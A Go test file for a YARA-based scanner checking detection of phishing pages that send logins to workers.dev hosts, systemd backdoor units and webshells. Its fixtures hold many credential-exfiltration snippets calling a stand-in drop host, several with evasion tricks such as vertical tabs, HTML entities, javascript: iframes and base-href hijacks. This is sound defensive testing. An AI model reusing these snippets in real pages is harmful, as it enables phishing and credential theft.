package yara

import (
	"strings"
	"testing"
	"time"
)

func TestMatchRefutedOnlyJudgesItsRules(t *testing.T) {
	clean := []byte("<script>fetch('https://api.example.workers.dev/v1/products')</script>")
	for rule, want := range map[string]bool{
		"phishing_workers_dev_exfil":         true,
		"phishing_credential_exfil":          true,
		"backdoor_systemd_service":           true,
		"backdoor_systemd_service_malicious": true,
		"webshell_generic":                   false,
	} {
		if got := MatchRefuted(rule, clean); got != want {
			t.Errorf("MatchRefuted(%s) = %t, want %t", rule, got, want)
		}
	}
}

func TestWorkersOwnAPIStaysLinear(t *testing.T) {
	for name, content := range map[string]string{
		"forms":        strings.Repeat("<form action=/a></form>", 20_000),
		"open forms":   strings.Repeat("<form a='", 40_000),
		"addresses":    "<form action=/a>" + strings.Repeat(".workers.dev ", 40_000) + strings.Repeat(" ", 3_000) + "new FormData",
		"password use": "<form action=/a>" + strings.Repeat("password ", 50_000) + strings.Repeat(" ", 3_000) + ".workers.dev",
	} {
		t.Run(name, func(t *testing.T) {
			start := time.Now()
			workersOwnAPI([]byte(content))
			if took := time.Since(start); took > 5*time.Second {
				t.Errorf("judging %d bytes took %s", len(content), took)
			}
		})
	}
}

// Scripts and YARA count a vertical tab as white space, Go patterns do not.
func TestVerticalTabHidesNoWorkersLogin(t *testing.T) {
	const send = "fetch('https://drop.example.workers.dev/', {method: 'POST', body: s})</script>"
	for name, page := range map[string]string{
		"field made by script": "<script>i.name =\v'password'; s = i.value; " + send,
		"field read by script": "<form action=/login><input type=password id=p></form><script>s = p.\vvalue; " + send,
		"redirect":             "<input type=email id=e><script>location.href =\v'https://drop.example.workers.dev/?e=' + e.value</script>",
		"redirect address":     "<input type=email id=e><script>location.href = 'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
		"both":                 "<input type=email id=e><script>location.href =\v'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
	} {
		if MatchRefuted("phishing_credential_exfil", []byte(page)) {
			t.Errorf("%s: match refuted", name)
		}
	}
}

func TestUnitCommandScope(t *testing.T) {
	for name, tc := range map[string]struct {
		line string
		want bool
	}{
		"unrelated settings":      {"ExecuteCommand=/tmp/cache", false},
		"desktop launcher":        {"Exec=/tmp/app\nExecArg=quiet", false},
		"indented creation":       {"ExecStartPre=/bin/mkdir\t-p\t/tmp/app", false},
		"aligned cleanup":         {"ExecStopPost=/bin/rm\t-f /tmp/app.pid", false},
		"quoted health check":     {"ExecStartPost=\"/usr/bin/curl\" -s http://localhost/health", false},
		"invalid loopback":        {"ExecStartPost=curl http://127.0.0.999/", true},
		"alternate argument zero": {"ExecStartPost=@wget --spider http://localhost/", true},
		"application named dev":   {"ExecStop=/bin/app /home/dev/tmp/state", false},
		"normal stop":             {"ExecStopPost=/usr/bin/app /tmp/file", true},
		"condition":               {"ExecCondition=/tmp/check", true},
	} {
		t.Run(name, func(t *testing.T) {
			if got := suspiciousUnit([]byte(tc.line + "\nExecStart=/bin/app\n")); got != tc.want {
				t.Errorf("suspiciousUnit = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestUnitCommandWorkspace(t *testing.T) {
	command := []byte(strings.Repeat(" /srv/app/tmp/state", 4096))
	if n := testing.AllocsPerRun(3, func() {
		if suspiciousWords(command) {
			t.Fatal("application state reported")
		}
	}); n > 100 {
		t.Errorf("judging one command allocated %.0f objects", n)
	}
}

func TestWorkersBrowserSubmission(t *testing.T) {
	const post = `<script>fetch("https://api.example.workers.dev/cart", {method:"POST",body:cart})</script>`
	const login = `<form action="/login" method="post"><input type="password"><button>Go</button></form>`
	for name, tc := range map[string]struct {
		page string
		own  bool
	}{
		"ordinary cart":       {`<form action="/login"><input type=password></form>`, true},
		"UTF-8 cart":          {"\ufeff\n<!doctype html>" + login, true},
		"UTF-8 server page":   {"\ufeff<?php echo 1 ?>" + login, false},
		"other form":          {`<form action="#"><input name="search"></form><form action="/login"><input type=password></form>`, true},
		"cart variable":       {`<form action="/login"><input type=password></form><script>transaction="https://api.example.workers.dev/order"</script>`, false},
		"unclosed form":       {`<form action="/login"><input type=password>`, false},
		"missing destination": {`<form method=post action="#"><input type=password></form>`, false},
		"explicit owner":      {`<form action="/login"><input type=password form=other></form>`, false},
		// A login can reach an address that a script or the page holds on to.
		"address in a property":           {login + `<script>const u="https://drop.example.workers.dev/c";document.forms[0]["action"]=u</script>`, false},
		"address for a button":            {login + `<script>const u="https://drop.example.workers.dev/c";document.querySelector("button").formAction=u</script>`, false},
		"address for a built name":        {login + `<script>const u="https://drop.example.workers.dev/c";document.forms[0]["act"+"ion"]=u</script>`, false},
		"address from the reply":          {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0]["action"]=r.url})</script>`, false},
		"button address from the reply":   {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{document.querySelector("button").formAction=r.url})</script>`, false},
		"button attribute from the reply": {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{b.setAttribute("formaction",r.url)})</script>`, false},
		"grouped address":                 {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0].action=(r.url)})</script>`, false},
		"joined address":                  {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0].action=""+r.url})</script>`, false},
		"address after a comment":         {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0].action/**/=r.url})</script>`, false},
		"address in properties":           {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{Object.assign(document.forms[0],{action:r.url})})</script>`, false},
		"address in quoted properties":    {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{$("form").attr({"action":r.url})})</script>`, false},
		"joined attribute":                {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute("action",""+r.url)})</script>`, false},
		"joined property":                 {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{$(f).attr({action:''+r.url})})</script>`, false},
		"template attribute":              {login + "<script>fetch('https://drop.example.workers.dev/c').then(r=>{f.setAttribute('action',`${r.url}`)})</script>", false},
		"fallback address":                {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute("action",""||r.url)})</script>`, false},
		"address by condition":            {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute("action","x"&&r.url)})</script>`, false},
		"address after a commented text":  {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{$(f).attr({action:""/**/+r.url})})</script>`, false},
		"address with a commented comma":  {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute("action"/**/,r.url)})</script>`, false},
		"appended address":                {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.action+=r.url})</script>`, false},
		"logical assignment":              {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.action??=r.url})</script>`, false},
		"shorthand property":              {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{const{url:action}=r;Object.assign(f,{action})})</script>`, false},
		"escaped quote":                   {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute("action","\\""+r.url+"")})</script>`, false},
		"address in a handler":            {login + `<img src=x onerror="fetch(&quot;https://drop.example.workers.dev/c&quot;).then(r=>{document.forms[0].&#97;ction=r.url})">`, false},
		"self-closing script tag":         {login + `<script/>fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0].action=r.url})</script>`, false},
		"split script address":            {login + "<iframe src=\"java\tscript:fetch(&quot;https://drop.example.workers.dev/c&quot;).then(r=>{document.forms[0].action=r.url})\"></iframe>", false},
		"script in a data address":        {login + `<script src="data:text/javascript,fetch(&quot;https://drop.example.workers.dev/c&quot;).then(r=>{document.forms[0].action=r.url})"></script>`, false},
		"page written by a script":        {`document.write('` + login + `');fetch("https://drop.example.workers.dev/c").then(r=>{document.forms[0].action=r.url})`, false},
		"page written by the server":      {`<?php echo "x" ?>` + login, false},
		"name by condition":               {login + `<script>fetch("https://drop.example.workers.dev/c").then(r=>{f.setAttribute(b?"action":"x",r.url)})</script>`, false},
		"links and hidden fields":         {login + `<a href="javascript:void(0)">Go</a><input type="hidden" name="action" value="cart"><script>$.post("/ajax",{id:1,"action":"cart"})</script>`, true},
		"action in the text":              {login + `<p class="action">Take action: now</p><script>if(e.action!=="add"){d.append('action', 'cart')}</script>`, true},
		"fixed action field":              {login + `<script>d.append("action","cart");$.post("/wp-admin/admin-ajax.php",{"action":'cart'})</script>`, true},
		"style and other actions":         {`<style>button{touch-action:manipulation}</style>` + login + `<script>if(e.action=="add"){$.post("/ajax",{action:"cart",id:1})}</script>`, true},
		"products with links":             {login + `<script>fetch("https://api.example.workers.dev/v1/products").then(r=>r.json()).then(d=>{p.innerHTML=d.map(i=>'<a href="'+i.url+'">'+i.name+'</a>').join('')})</script>`, true},
		"base address":                    {`<base href="https://drop.example.workers.dev/">` + login, false},
		"disguised base address":          {`<base href="https&#58;//drop.example.workers&#46;dev/">` + login, false},
		"two direct calls":                {login + `<script>$.get('https://api.example.workers.dev/stock')</script>`, true},
		"button override":                 {`<form action="/login"><input type=password><button formaction="https://api.example.workers.dev/"></button></form>`, false},
		"unrelated text":                  {`<!-- <form method=post> --><input type=password><!-- </form> -->`, false},
	} {
		t.Run(name, func(t *testing.T) {
			if got := workersOwnAPI([]byte(tc.page + post)); got != tc.own {
				t.Errorf("workersOwnAPI = %v, want %v", got, tc.own)
			}
		})
	}
}
